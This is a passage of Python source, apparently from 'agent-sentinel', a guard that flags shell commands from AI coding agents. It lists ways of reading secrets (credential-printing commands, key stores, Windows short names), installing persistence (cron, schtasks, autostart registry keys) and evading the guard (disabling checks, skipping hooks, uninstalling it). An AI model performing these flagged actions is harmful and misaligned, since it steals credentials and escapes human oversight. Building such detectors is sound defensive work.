    elif program == "helm" and _HELM_FETCHES.intersection(lowered[:3]):
        if any(_REMOTE_ADDRESS.match(value) for value in _values_given(words, ("--repo",))) or remote:
            return "'helm' with a chart from an address given on the command line"
    elif program in ("terraform", "tofu") and "init" in lowered[:3]:
        if any(re.search(r"://|^git::|^github\.com/", value) for value in _values_given(lowered, ("-from-module",))):
            return f"'{program} init -from-module' with a module from another host"
    elif program == "mshta" and (remote or any(word.startswith(("javascript:", "vbscript:")) for word in lowered)):
        return "'mshta' given an address or a script, which it runs as a program"
    return None


def _spellings(word: str) -> Iterator[str]:
    """A word, and what a file check must also see in it: its comma-separated parts (a PowerShell list,
    'a','b'), the plain form of a path written in a roundabout way (.claude/./settings.json), and the path
    as Windows opens it, with the dots and blanks at the end of each part left out (".claude./x" opens
    ".claude/x")."""
    yield word
    parts = [part for part in word.split(",") if part] if "," in word else [word]
    for part in parts:
        if part is not word:
            yield part
        if _ROUNDABOUT_PATH.search(part):
            yield posixpath.normpath(part.replace("\\", "/"))
        if _TRAILING_DOTS.search(part):
            yield _TRAILING_DOTS.sub("", part)


# Dots and blanks at the end of a part of a path, after a character that is neither: Windows leaves them out
# when it opens the path (".claude." is ".claude", "auth.json " is "auth.json"); ".." and "." stay.
_TRAILING_DOTS = LazyPattern(r"(?<=[^\\/:.\s])[. ]+(?=[\\/:]|$)")


def _named_files(command: _Command) -> Iterator[str]:
    """Every word of a command that may name a file it reads: the program's own word, its words, its
    redirections and the words of its PowerShell groups."""
    for word in (command.written, *command.words, *command.targets, *command.groups):
        yield from _spellings(word)


# Commands that print a credential, each with the words that make it one, as its vendor's own page says
# (read 2026-12-07): gh auth token ("outputs the authentication token") and gh auth status -t/--show-token
# ("Display the auth token"); gcloud auth print-access-token, print-identity-token and application-default
# print-access-token ("print an access token"); az account get-access-token ("Get a token for utilities to
# access Azure"); aws configure export-credentials ("display the credentials") and aws sts get-session-token
# (an access key ID, a secret access key and a session token); git credential fill (the username and password
# "are then printed to stdout"); kubectl config view --raw ("Display raw byte data and sensitive data") and
# --flatten, with which its view.go does not redact the credentials either (read 2026-12-08).
# The words are the command's words that are not options, next to one another, wherever they stand among
# the options; an option named after them must be there too.
_CREDENTIAL_PRINTERS: tuple[tuple[str, tuple[str, ...], tuple[str, ...]], ...] = (
    ("gh", ("auth", "token"), ()),
    ("gh", ("auth", "status"), ("-t", "--show-token")),
    ("gcloud", ("auth", "print-access-token"), ()),
    ("gcloud", ("auth", "print-identity-token"), ()),
    ("gcloud", ("auth", "application-default", "print-access-token"), ()),
    ("az", ("account", "get-access-token"), ()),
    ("aws", ("configure", "export-credentials"), ()),
    ("aws", ("sts", "get-session-token"), ()),
    ("git", ("credential", "fill"), ()),
    ("kubectl", ("config", "view"), ("--raw", "--flatten")),
    # Since 0.51 the commands of password managers and key stores that print a stored secret: 1Password's
    # `op read` and `op item get`, `pass show` and `gopass show`, Vault's `kv get` and `read`, the macOS
    # keychain's find-generic-password and find-internet-password with -w or -g (which print the password)
    # and dump-keychain -d, libsecret's `secret-tool lookup`, Python keyring's `keyring get`, Bitwarden's
    # `bw get`, LastPass' `lpass show` and Doppler's `doppler secrets`.
    ("op", ("read",), ()), ("op", ("item", "get"), ()),
    ("pass", ("show",), ()), ("gopass", ("show",), ()),
    ("vault", ("kv", "get"), ()), ("vault", ("read",), ()),
    ("security", ("find-generic-password",), ("-w", "-g")), ("security", ("find-internet-password",), ("-w", "-g")),
    ("security", ("dump-keychain",), ("-d",)),
    ("secret-tool", ("lookup",), ()), ("keyring", ("get",), ()), ("bw", ("get",), ()), ("lpass", ("show",), ()),
    ("doppler", ("secrets",), ()),
)
_CREDENTIAL_PRINTER_PROGRAMS = frozenset(name for name, _, _ in _CREDENTIAL_PRINTERS)
# The options of these programs that take a value as the next word, which is then no word of the command:
# kubectl's global options of type string, int, duration and the like (kubectl's reference page, read
# 2026-12-09) and those of kubectl config view (-o, --template). Its flags, --merge (a value only after
# "=") among them, take none. "kubectl --kubeconfig x config view --raw" is the command it looks.
_CREDENTIAL_PRINTER_VALUES: dict[str, frozenset[str]] = {
    "kubectl": frozenset({
        "--as", "--as-group", "--as-uid", "--azure-container-registry-config", "--cache-dir",
        "--certificate-authority", "--client-certificate", "--client-key", "--cloud-provider-gce-l7lb-src-cidrs",
        "--cloud-provider-gce-lb-src-cidrs", "--cluster", "--context", "--default-not-ready-toleration-seconds",
        "--default-unreachable-toleration-seconds", "--kubeconfig", "--log-backtrace-at", "--log-dir", "--log-file",
        "--log-file-max-size", "--log-flush-frequency", "-n", "--namespace", "--password", "--profile",
        "--profile-output", "--request-timeout", "-s", "--server", "--stderrthreshold", "--tls-server-name",
        "--token", "--user", "--username", "-v", "--v", "--vmodule", "-o", "--output", "--template"}),
}


# Programs that are kubectl under another name: OpenShift's oc (kubectl's commands, config view --raw among
# them, with its own beside them), and the kubectl that microk8s and k3s ship ("microk8s kubectl", the snap's
# "microk8s.kubectl", "k3s kubectl"; their own pages, read 2026-12-10).
_KUBECTL_NAMES = frozenset({"oc", "microk8s.kubectl"})
_KUBECTL_CARRIERS = frozenset({"microk8s", "k3s"})
# The values that turn a flag of these Go programs off ("--raw=false"): the false ones of Go's
# strconv.ParseBool, which their flag library reads a flag's value with; any other value leaves it on.
_FLAG_OFF = frozenset({"false", "0", "f"})


def _prints_a_credential(program: str, words: tuple[str, ...]) -> str | None:
    """The command of _CREDENTIAL_PRINTERS a command is, if it is one: "gh auth token", "aws --profile p sts
    get-session-token", "kubectl config view --raw=true", "gh auth status -at" (a group of short options).
    An option given a false value ("--raw=false") is not given, unless it is given again after; oc and the
    kubectl of microk8s and k3s are read as kubectl."""
    if program in _KUBECTL_CARRIERS:
        first = next((at for at, word in enumerate(words) if not word.startswith("-")), None)
        if first is None or words[first].lower() != "kubectl":
            return None
        program, words = "kubectl", words[first + 1:]
    elif program in _KUBECTL_NAMES:
        program = "kubectl"
    if program not in _CREDENTIAL_PRINTER_PROGRAMS:
        return None
    plain = [word.lower() for word in _positional(words, _CREDENTIAL_PRINTER_VALUES.get(program, frozenset()))]
    options: dict[str, bool] = {}
    for word in words:
        if word.startswith("--"):
            name, equals, value = word.lower().partition("=")
            options[name] = not (equals and value in _FLAG_OFF)
        elif word[:1] == "-" and word[2:3] == "=":
            options[word[:2]] = word[3:].lower() not in _FLAG_OFF
        elif word[:1] == "-":
            options.update(("-" + letter, True) for letter in word[1:])
    for name, subcommand, needed in _CREDENTIAL_PRINTERS:
        given = [option for option in needed if options.get(option)]
        if program != name or needed and not given:
            continue
        length = len(subcommand)
        if any(tuple(plain[at:at + length]) == subcommand for at in range(len(plain) - length + 1)):
            return " ".join((name, *subcommand, *given[:1]))
    return None


# A whole part of a path that is a Windows short (8.3) name: what _SHORT_NAME finds in a word.
_SHORT_PART = LazyPattern(r"([^\\/:.~\s]{1,8})~[0-9]{1,6}(?:\.([^\\/:.~\s]{1,3}))?")
_MAX_SHORT_PARTS = 4  # short names read in one word; a word with more counts as naming a protected file
# The hidden folders, lowercased: a short name inside one may stand for any of its entries.
_HIDDEN_FOLDERS_LOWERED = frozenset(name.lower() for name in _HIDDEN_FOLDERS)


def _short_name_of(part: str, name: str) -> bool:
    """Whether Windows may have given a file or folder of this long name the short name `part`: the long
    name's leading dots left out, its letters before the "~" are how its base starts (at least three of
    them), and its extension starts as the short one's (none for none). A short name made from a hash of
    the long one, as Windows makes after four that start alike, is not seen, as in
    _short_for_a_protected_folder."""
    found = _SHORT_PART.fullmatch(part)
    if found is None or len(found.group(1)) < 3:
        return False
    base, dot, extension = name.lstrip(".").lower().rpartition(".")
    base, extension = (base, extension) if dot else (extension, "")
    return (base.replace(".", "").replace(" ", "").startswith(found.group(1).lower())
            and extension[:3] == (found.group(2) or "").lower())


# After 0.72: a key store by the ending of its name, wherever it is kept: a PKCS #12 bundle (.p12, .pfx), a
# Java key store (.jks, .keystore), a KeePass database (.kdbx) and an OpenVPN profile (.ovpn), each of which
# holds private keys or passwords (the secret extensions cc-safety-net's secret protection lists, read through
# a research pass on 2026-12-23; ".pem" is left out, as most files of that ending are public certificates). A
# name spelled only through a wildcard ("*.jks") lists such files and reads none.
_KEY_STORE = LazyPattern(r"[^\\/\s*?\[\]{}]\.(?:p12|pfx|jks|keystore|kdbx|ovpn)$", re.IGNORECASE)
# `docker compose config` with one of these prints no value of a variable: it only checks the file, lists
# names, or leaves the variables as they are written.
_COMPOSE_PRINTS_NO_VALUES = frozenset({"-q", "--quiet", "--no-interpolate", "--services", "--volumes", "--images",
                                       "--profiles", "--networks", "--hash", "--variables"})
_COMPOSE_VALUE_OPTIONS = frozenset({"-f", "--file", "-p", "--project-name", "--project-directory", "--env-file",
                                    "--profile", "--ansi", "--progress", "--parallel", "-c", "--context", "-H",
                                    "--host", "--config", "-l", "--log-level"})


def _read_through_short_names(word: str) -> bool:
    """Whether a word a command reads may name a protected file through Windows short names (CLAUDE~1,
    CREDEN~1.JSO), which the text tests cannot see: each short name is read as each protected folder (or,
    for the last part, protected file) it may stand for, and the word so spelled is tested; a short name
    that is the last part of a path inside a protected hidden folder may stand for any of its entries
    (.claude/CREDEN~1.JSO), and counts. More than _MAX_SHORT_PARTS short names count too. Each short name
    is also kept as it is, so the readings are at most (1 + the protected names that start alike) to the
    power of _MAX_SHORT_PARTS."""
    if "~" not in word:
        return False
    parts = re.split(r"([\\/:])", word)
    places = [at for at in range(0, len(parts), 2) if _SHORT_PART.fullmatch(parts[at])]
    if not places:
        return False
    if len(places) > _MAX_SHORT_PARTS:
        return True
    last = len(parts) - 1
    spelled = [parts]
    for at in places:
        names = [*_HIDDEN_FOLDERS, *((file.name for file in _PROTECTED_FILES) if at == last else ())]
        following: list[list[str]] = []
        for spelling in spelled:
            if at == last and at >= 2 and spelling[at - 2].rstrip(". ").lower() in _HIDDEN_FOLDERS_LOWERED:
                return True
            following.append(spelling)  # the short name of an ordinary file, as it may well be
            following.extend([*spelling[:at], name, *spelling[at + 1:]] for name in names
                             if _short_name_of(spelling[at], name))
        spelled = following
    return any(_SECRET_WORD.search("".join(spelling)) for spelling in spelled)


def _secret_read(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    program, words = command.program, command.words
    for word in _named_files(command):
        if _KEY_STORE.search(word):  # first: the templates' pattern names these too, and says less of why
            return f"word '{_shortened(word)}', a key store by its ending"
        if _SECRET_WORD.search(word):
            return f"word '{word}'"
        if _read_through_short_names(word):
            return f"word '{_shortened(word)}' (a Windows short name, which may stand for a protected file)"
    found = _expanded_word(command, values)
    if found is not None:
        expanded, past_a_bound = found
        if past_a_bound:
            return f"word '{_shortened(expanded)}'{_PAST_A_BOUND}"
        return f"word '{_shortened(expanded)}', which the shell may expand to a protected name"
    positional = _positional(words)
    if program == "printenv":
        return "program 'printenv'"
    # The subcommand is the first word that is no option and no option's value (-f FILE, -p NAME).
    named = _positional(words, _COMPOSE_VALUE_OPTIONS)
    composes = (named[1:2] == ["config"] if program in ("docker", "podman", "nerdctl") and named[:1] == ["compose"]
                else named[:1] == ["config"] if program in ("docker-compose", "podman-compose") else False)
    if composes and not _COMPOSE_PRINTS_NO_VALUES.intersection(word.lower().partition("=")[0] for word in words):
        return (f"'{program} compose config'".replace("-compose compose", "-compose")
                + ", which prints the compose file with the values of the folder's .env filled in")
    if program == "env" and not [word for word in positional if not _ASSIGNMENT.match(word)]:
        return "program 'env' with no command"
    if program == "set" and command.shell == "bash" and not words:
        return "program 'set' with no arguments"
    if program == "export" and all(word == "-p" for word in words):
        return "program 'export' with no names"
    if program in ("declare", "typeset") and words and not positional and all(
            set(word[1:]) <= set("px") for word in words):
        return f"program '{program}' listing variables"
    if program in _ENV_LISTERS and any(word.lower().startswith("env:") for word in words):
        return f"program '{program}' with env:"
    printer = _prints_a_credential(program, words)
    if printer is not None:
        return f"'{printer}', which prints a credential"
    if command.shell == "powershell" and any(_DOTNET_ENVIRONMENT.search(word) for word in (program, *words)):
        return "[Environment]::GetEnvironmentVariables"
    return None


def _protected(word: str, shell: str = "bash", values: dict[str, list[str]] | None = None) -> bool:
    """True if a word a command writes to (or changes into) names an agent's configuration, a credential file,
    the code agent-sentinel runs from or $PROFILE, has a Windows short name in it, which may stand for any
    of them, or may be expanded by the shell to a protected name (_may_be_hidden, _may_be_protected_entry,
    _may_reach_installed_code).

    The word is read as written and as what the same command line shows its variables to hold
    (_resolved): "p=~/.agent-sentinel; cp x $p/policy.json" writes the policy the line spells out.
    """
    return any(
        any(_PROTECTED_TARGET.search(spelling) or _PROFILE_VARIABLE.match(spelling) or _SHORT_NAME.search(spelling)
            for spelling in _spellings(candidate))
        or _may_be_hidden(candidate, shell) or _may_be_protected_entry(candidate, shell)
        or _may_reach_installed_code(candidate, shell)
        for candidate in _readings(word, shell, values or {}))


def _short_note(word: str) -> str:
    return " (a Windows short name, which may stand for any file)" if _SHORT_NAME.search(word) else ""


def _write_targets(words: Iterable[str]) -> Iterator[str]:
    """The words a writing program may write to: those that are not options, and the values of options
    written with them (--target-directory=x, -Destination:x)."""
    for word in words:
        if word.startswith("-") and word != "-":
            value = re.split(r"[=:]", word, maxsplit=1)[1:]
            if value and value[0]:
                yield type(word)(value[0])  # a word whose wildcards were quoted stays one
        else:
            yield word


def _renamed_to(words: Iterable[str]) -> Iterator[str]:
    """The paths a rename writes to (_RENAMERS): each name it is given without a folder, put into the folder
    of each path it is given with one. A protected name that stands alone ("CLAUDE.md") already counts
    as written; this is for the names that are protected only in a folder ("evil.pth" in site-packages).
    """
    targets = list(_write_targets(words))
    paths = [word for word in targets if "/" in word or "\\" in word][:_MAX_RENAMED]
    names = [word for word in targets if "/" not in word and "\\" not in word][:_MAX_RENAMED]
    for path in paths:
        folder = path[:max(path.rfind("/"), path.rfind("\\")) + 1]
        for name in names:
            # A word whose wildcards were all quoted stays one only where both of its halves were.
            quoted = isinstance(path, _Literal) and isinstance(name, _Literal)
            yield _Literal(folder + name) if quoted else folder + name


# A file named ".git" in a folder (a "gitfile") holds "gitdir: <path>", and git run in that folder (git -C sub
# status) takes the folder named there for its own and reads the configuration in it, which the agent may
# have written (gitrepository-layout, read 2026-12-10; git 2.53 ran its core.fsmonitor on 2026-12-09); a
# link named ".git" does the same. So writing one, copying, moving or linking one into place, is a write of
# git's configuration. Removing one, or changing its mode, makes none: those programs are left out.
_LEAVE_NO_GIT_FILE = frozenset({"rm", "unlink", "remove-item", "ri", "del", "erase", "chmod", "chown"})
# PowerShell's cmdlets that write text to the path they are given: their first word that is no option is
# the path, and the words after it, and after -Value, are the text (".git" added to a .dockerignore).
_CONTENT_CMDLETS = frozenset({"set-content", "sc", "add-content", "ac", "out-file"})


def _a_git_file(word: str) -> bool:
    """Whether a path's last part is ".git", as Windows opens it: in any case, with dots or blanks after it
    or a stream of it (".git::$DATA") left out."""
    last = re.split(r"[\\/]", word)[-1].partition(":")[0]
    return last.rstrip(". ").lower() == ".git"


def _a_git_file_written(command: _Command) -> str | None:
    """The ".git" file a command writes, if it writes one: a redirection to one, or a word of a program that
    writes (_PROGRAM_WRITERS) naming one, but for _LEAVE_NO_GIT_FILE and the text a content cmdlet writes."""
    for target in command.targets:
        if _a_git_file(target):
            return target
    program, words = command.program, list(command.words)
    if program not in _PROGRAM_WRITERS or program in _LEAVE_NO_GIT_FILE:
        return None
    if program in _CONTENT_CMDLETS:
        if not any(word.startswith("-") for word in words):
            words = words[:1]
        else:
            words = [word for at, word in enumerate(words) if not (
                at and len(words[at - 1]) > 2 and "-value".startswith(words[at - 1].lower()))]
    return next((word for word in _write_targets(words) if _a_git_file(word)), None)


def _config_write(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    shell = command.shell
    for target in command.targets:
        if _protected(target, shell, values):
            return f"a redirection to '{target}'{_short_note(target)}"
    program, words = command.program, command.words
    git_file = _a_git_file_written(command)
    if git_file is not None:
        return f"a write to '{_shortened(git_file)}', a '.git' file, which tells git where its folder is"
    if program == "find" and _find_changes_what_it_finds(command):
        if _find_may_reach_protected(words):
            return "program 'find' changes the files it finds, and its tests do not rule out protected ones"
        # The installed code is told by the folder and not by a name a -name test could rule out ("*.pth" is
        # every model file too), so a find counts here by where it is told to look.
        given = next((word for word in words if _names_installed_code(word, shell, values)), None)
        if given is not None:
            return f"program 'find' changes the files it finds, and '{_shortened(given)}' is installed code"
    writes = _program_writes(command)
    if writes:
        for word in (*_write_targets(words), *command.groups):
            if _protected(word, shell, values):
                return f"program '{program or command.written}' with '{word}'{_short_note(word)}"
    if _gives_a_second_name(program, list(words)):
        for word in _write_targets(words):
            if any(_PROTECTED_FOLDER.search(spelling) for spelling in _spellings(word)):
                return f"program '{program}' gives the protected folder '{_shortened(word)}' a second name"
    if program in _RENAMERS:
        for word in _renamed_to(words):
            if _protected(word, shell, values):
                return f"program '{program}' renames a file to '{_shortened(word)}'"
    if shell == "powershell" and (writes or command.targets):
        # Set-Content ($HOME + '\.agent-' + 'sentinel\policy.json'): the target's name is put together.
        for word in command.groups:
            if _starts_a_hidden_name(word):
                return f"a write to a name built from '{word}', which starts a protected folder's name"
    if writes and command.fed is not None:
        # find ~ -name policy.json | xargs -I{} cp x {}: the names come from the pipeline.
        for other in earlier:
            if other.program == "find" and _find_may_reach_protected(other.words) or any(
                    _protected(word, other.shell, values) for word in other.words):
                return f"program '{program}' with names from '{other.program}', which may be protected files"
    if program == "find":
        for written in _find_output_files(list(words)):
            if _protected(written, shell, values):
                return f"'find' writing its output to '{_shortened(written)}'{_short_note(written)}"
    if program == "git":
        for written in _git_output_files(list(words)):
            if _protected(written, shell, values):
                return f"'git' writing its output to '{_shortened(written)}'{_short_note(written)}"
        folder = _git_hooks_folder_set(list(words))
        if folder is not None:
            return f"'git' told to take its hooks from '{_shortened(folder)}'"
        skipped = _git_hooks_skipped(list(words))
        if skipped is not None:
            return f"'git {skipped}', which skips the repository's hooks"
        destination = _git_destination_changed(list(words))
        if destination is not None:
            return destination
        kept = _git_program_kept(list(words))
        if kept is not None:
            return kept
    if program == "launchctl" and command.words[:1] == ("submit",):
        return "'launchctl submit', which leaves a job that launchd keeps running, and starts again when it stops"
    return (_changes_what_an_agent_loads(command) or _switched_off(command) or _a_lasting_setting(command)
            or _package_source_changed(command) or _guard_removed(command))


def _program_writes(command: _Command) -> bool:
    """Whether the program writes to the files it is given (cp, tee, sed -i, Set-Content, [IO.File]::...)."""
    program, words = command.program, command.words
    return program in _PROGRAM_WRITERS or (
        program in _IN_PLACE_EDITORS and any(word.startswith(("-i", "--in-place", "-pi")) for word in words)) or (
        _writes_as_it_is_run(program, list(words))) or (
        command.shell == "powershell" and any(_DOTNET_WRITE.search(word) for word in (command.written, *words)))


# ---- persistence (see "persistence" in the module docstring) ------------------------------------------------
#
# Read on 2026-12-11 in each program's manual: crontab(1) and at(1) (cronie, and the at package of
# Debian), systemctl(1) and systemd-run(1) (systemd 257), launchctl(1) (ss64.com's copy), schtasks,
# sc.exe create and reg add (Microsoft Learn), and the ScheduledTasks module's and New-Service's help.
# The options that only show, test or remove what is there, after which nothing new runs later.
_CRONTAB_SHOWS = frozenset({"-l", "-r", "-T", "-V", "-h", "--help", "--version"})
_AT_SHOWS = frozenset({"-l", "-d", "-r", "-c", "-V", "--help", "--version"})
# systemctl's subcommands that make a unit start again later: at boot, at login, or with another unit.
_SYSTEMCTL_LASTING = frozenset({"enable", "reenable", "link", "preset", "preset-all", "add-wants", "add-requires",
                                "edit", "set-default"})
# systemctl's options that take a value as the next word.
_SYSTEMCTL_WITH_VALUE = frozenset({"-t", "--type", "-p", "--property", "-s", "--signal", "-H", "--host", "-M",
                                   "--machine", "-n", "--lines", "-o", "--output", "--root", "--image", "--kill-whom",
                                   "--job-mode", "--what", "--when", "--timestamp", "--preset-mode", "--state",
                                   "--boot-loader-entry", "--boot-loader-menu", "--reboot-argument", "--drop-in"})
# systemd-run's options that leave a timer, which starts the command later.
_SYSTEMD_RUN_TIMERS = ("--on-active", "--on-boot", "--on-startup", "--on-unit-active", "--on-unit-inactive",
                       "--on-calendar", "--on-clock-change", "--on-timezone-change", "--timer-property")
_LAUNCHCTL_LASTING = frozenset({"load", "bootstrap", "enable", "submit"})
# PowerShell commands that register a task, a job or a service.
_POWERSHELL_SCHEDULERS = frozenset({"register-scheduledtask", "set-scheduledtask", "register-scheduledjob",
                                    "new-service", "new-jobtrigger", "add-jobtrigger"})
_PROPERTY_SETTERS = frozenset({"set-itemproperty", "new-itemproperty", "new-item", "set-item", "copy-itemproperty"})
# Where Windows looks for programs to start by itself, in the registry: the Run keys, Winlogon's Shell and
# Userinit, Image File Execution Options (a "debugger" that runs in place of a program), Active Setup and the
# script settings of the group policy.
_AUTOSTART_KEY = LazyPattern(
    r"(?i)\\(?:currentversion\\(?:run|runonce|runonceex|runservices|runservicesonce|policies\\explorer\\run)"
    r"|windows nt\\currentversion\\(?:winlogon|image file execution options|windows)"
    r"|active setup\\installed components|group policy\\scripts)(?:\\|$)"
)
# Folders whose files start by themselves (templates.AUTOSTART_PATH_PATTERN, which the write tools are refused).
_AUTOSTART_FOLDER = LazyPattern(AUTOSTART_PATH_PATTERN, re.IGNORECASE)


def _key_name(found: str) -> str:
    """The last name of a registry key _AUTOSTART_KEY found: "Run", "Winlogon"."""
    return found.strip("\\").rsplit("\\", 1)[-1]


def _persistence(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    """What in the command leaves something that runs later, outside the session; None when nothing does."""
    program, words, shell = command.program, list(command.words), command.shell
    lowered = [word.lower() for word in words]
    if program == "crontab" and not _CRONTAB_SHOWS.intersection(words):
        return "'crontab', which installs a table of jobs that cron runs later, outside the session"
    if program in ("at", "batch") and not _AT_SHOWS.intersection(words):
        return f"'{program}', which leaves a job that runs later, outside the session"
    if program == "systemctl":
        rest = _positional(words, _SYSTEMCTL_WITH_VALUE)
        if rest and rest[0].lower() in _SYSTEMCTL_LASTING:
            return f"'systemctl {rest[0].lower()}', which makes a unit start again later (at boot, at login)"
    if program == "systemd-run":
        timer = next((word for word in lowered if word.split("=", 1)[0] in _SYSTEMD_RUN_TIMERS), None)
        if timer is not None:
            return f"'systemd-run {_shortened(timer)}', which leaves a timer that runs the command later"
    if program == "launchctl" and lowered[:1] and lowered[0] in _LAUNCHCTL_LASTING:
        return f"'launchctl {lowered[0]}', which leaves a job that launchd starts by itself"
    if program == "schtasks" and any(word.lstrip("/-") in ("create", "change") for word in lowered):
        return "'schtasks' told to create or change a scheduled task"
    if program in _POWERSHELL_SCHEDULERS:
        return f"'{command.written or program}', which registers a task, a job or a service that runs later"
    if program == "sc" and (shell != "powershell" or command.written.lower().endswith(".exe")) and (
            lowered[:1] and lowered[0] in ("create", "config")):
        return f"'sc {lowered[0]}', which creates or changes a Windows service"
    if program == "reg" and lowered[:1] and lowered[0] in ("add", "import", "restore", "copy", "load"):
        if lowered[0] != "add":
            return f"'reg {lowered[0]}', which writes registry settings the line does not show"
        key = next((found for word in words[1:2] if (found := _AUTOSTART_KEY.search(word))), None)
        if key is not None:
            return f"'reg add' to the key '{_key_name(key.group(0))}', which Windows starts programs from"
    if program in _PROPERTY_SETTERS:
        key = next((found for word in (*words, *command.groups) if (found := _AUTOSTART_KEY.search(word))), None)
        if key is not None:
            return (f"'{command.written or program}' with the key '{_key_name(key.group(0))}', which Windows "
                    "starts programs from")
    places = list(command.targets)
    if _program_writes(command):
        places.extend(_write_targets(words))
    elif program == "git":
        places.extend(_git_output_files(list(words)))
    elif program == "find":
        places.extend(_find_output_files(list(words)))
    for word in places:
        if any(_AUTOSTART_FOLDER.search(spelling) for spelling in _spellings(word)):
            return f"a write to '{_shortened(word)}', a folder whose programs start by themselves"
    return None


def _changes_what_an_agent_loads(command: _Command) -> str | None:
    """What an agent program is told that changes what an agent loads (_AGENT_PROGRAMS): one of its
    subcommands that installs, enables or removes a plugin, an extension, a skill or an MCP server, or
    an option that loads one for the run. None for any other program and any other command of these.

    The subcommand is the first words that are not options. Which of a program's options take a value
    is not known here, so a word after an option may be that option's value or the subcommand: it is
    read as the subcommand when it spells one and passed over when it does not ("claude --model opus
    plugin install x", "claude --debug plugin install x"). A word that is neither ends the reading, so
    a prompt that only talks about these commands is not one ("claude -p 'how do I ...'" is one word).
    Words after a "--" belong to something else: the server command of "mcp add".
    """
    program, words = _as_agent_sentinel(command)
    entry = _AGENT_PROGRAMS.get(program)
    if entry is None:
        return None
    starts = _AGENT_SUBCOMMAND_STARTS[program]
    path: tuple[str, ...] = ()
    reading, after_option = True, False
    for word in words:
        lowered = word.lower()
        if lowered == "--":
            break
        if lowered.startswith("-") and lowered != "-":
            option = _agent_option(word, entry.options)
            if option is not None:
                return f"'{program} {option}', which changes what the agent loads"
            after_option = "=" not in lowered
            continue
        if reading:
            longer = (*path, lowered)
            if longer in entry.changing:
                if program == "agent-sentinel":
                    return (f"'agent-sentinel {' '.join(longer)}', which only a person may run: it loosens or "
                            "removes what agent-sentinel checks")
                return f"'{program} {' '.join(longer)}', which changes what the agent loads"
            if longer in starts:
                path = longer
            elif not after_option:
                reading = False  # the options are still looked at
        after_option = False
    return None


def _as_agent_sentinel(command: _Command) -> tuple[str, tuple[str, ...]]:
    """The program and its words, with "python -m agent_sentinel ..." read as "agent-sentinel ..."."""
    if _PYTHONS.fullmatch(command.program):
        module = _python_module(list(command.words))
        if module is not None and module[0] in _OWN_MODULES:
            return "agent-sentinel", tuple(module[1])
    return command.program, command.words


def _guard_removed(command: _Command) -> str | None:
    """A package manager told to take agent-sentinel itself out (pip uninstall agent-sentinel-mcp, python -m
    pip uninstall, pipx uninstall, uv pip uninstall, uv tool uninstall): the hooks then have no program to
    run. None for any other command, and for an uninstall of another package."""
    program, words = command.program, list(command.words)
    module = _python_module(words) if _PYTHONS.fullmatch(program) else None
    if module and _PYTHON_PACKAGE_MODULES.fullmatch(module[0]):
        program, words = module[0], module[1]
    if not (_PIPS.fullmatch(program) or program in ("pipx", "uv", "conda", "mamba", "micromamba", "poetry", "pdm")):
        return None
    positional = [word.lower() for word in _positional(words)]
    if not any(word in _UNINSTALL_WORDS for word in positional[:3]):
        return None
    for word in positional:
        name = re.sub(r"[-_.]+", "-", re.split(r"[\[=<>!~; ]", word, maxsplit=1)[0])
        if name in _OWN_PACKAGES:
            return f"'{command.program}' told to uninstall '{name}', which takes agent-sentinel itself out"
    return None


def _switched_off(command: _Command) -> str | None:
    """An option that starts an agent program with its checks off (_AgentProgram.switches), in each form
    the program's pages show for it: "--opt", "--opt value", "--opt=value", and for a short one "-s value",
    "-svalue" and "-s=value"; a short one that takes no value also among others in one word ("-dy"). None
    for any other option, and for an option given another value ("--permission-mode plan").

    Words after a "--" are the prompt or another program's. Whether these programs take a long option
    shortened ("--yol") no page read says, so a word that is the start of one of the program's options
    listed here, and no option listed here itself, is unreadable; so is such an option given a value
    chosen when the command runs ("--sandbox $MODE")."""
    entry = _AGENT_PROGRAMS.get(command.program)
    if entry is None or not entry.switches:
        return None
    long_names = [name for switch in entry.switches for name in switch.names if name.startswith("--")]
    long_names += [option for option in entry.options if option.startswith("--")]
    words = command.words
    for at, word in enumerate(words):
        if word == "--":
            break
        if not word.startswith("-") or word == "-":
            continue
        for switch in entry.switches:
            given = _switch_given(word, words[at + 1:at + 2], switch)
            if given is not None:
                return f"'{command.program} {given}', which starts it with its checks off"
        written = word.partition("=")[0].lower()
        if written.startswith("--") and len(written) > 2 and written not in long_names:
            meant = next((name for name in long_names if name.startswith(written)), None)
            if meant is not None:
                raise Unreadable(f"'{command.program}' is given '{_shortened(word)}', which may be '{meant}' "
                                 f"shortened, if the program takes an option so")
    return None


def _switch_given(word: str, following: tuple[str, ...], switch: _Switch) -> str | None:
    """The option and value one word (with the word after it) gives of a switch, as the operator is shown
    it ("--sandbox danger-full-access"); None when it gives none of it, or a value that leaves the checks on."""
    for name in switch.names:
        if name.startswith("--"):
            written, equals, value = word.partition("=")
            if written.lower() != name:
                continue
            if not switch.values:
                return name
            given: str | None = value if equals else (following[0] if following else None)
        elif not switch.values:
            if re.fullmatch(r"-[A-Za-z]+", word) and name[1] in word[1:]:
                return name
            continue
        elif word == name:
            given = following[0] if following else None
        elif word.startswith(name):
            given = word[len(name):].removeprefix("=")
        else:
            continue
        if given is None:
            return None
        if _AN_EXPANSION.search(given) or "`" in given:
            raise Unreadable(f"the value of '{name}' is chosen when the command runs ('{_shortened(given)}')")
        if given.lower() in switch.values:
            return f"{name} {given}"
    return None


def _agents_started_with_checks_off(commands: list[_Command], budget: _Budget) -> Iterator[Finding]:
    """config_write for each agent program the line runs while the same line sets one of its variables that
    starts it with its checks off or with another folder of settings (_agent_variables_set): VAR=x claude,
    env VAR=x codex, export VAR=x; claude, $env:VAR = 'x'; qwen. Set in an earlier call, a variable is no more
    seen than any other the line does not show."""
    for command in commands:
        names = [name for program, name in budget.agents_set if program == command.program]
        if names:
            shown = ", ".join(dict.fromkeys(names))
            yield _finding(CONFIG_WRITE, command, f"'{command.program}' run with {shown} set, which starts it "
                                                  f"with its checks off or with another folder of settings")


# Variables that switch off the hooks a repository runs through a hook manager: husky's HUSKY=0 (husky's
# documentation, "Skipping Git hooks"), pre-commit's SKIP=<hook ids> and PRE_COMMIT_ALLOW_NO_CONFIG=1, which
# lets a commit pass where the configuration is missing (pre-commit.com, read 2026-12-11). Each is read only
# in a line that runs git: SKIP is a name other programs use too.
_HOOK_SKIPPING_VARIABLES = {"husky": ("0", "false"), "skip": None, "pre_commit_allow_no_config": None}


def _skips_hooks(name: str, value: str | None) -> bool:
    """Whether setting the variable `name` to `value` (None: not known) switches a hook manager's hooks off."""
    lowered = name.lower()
    if lowered not in _HOOK_SKIPPING_VARIABLES:
        return False
    if value is None or _AN_EXPANSION.search(value) or "`" in value:
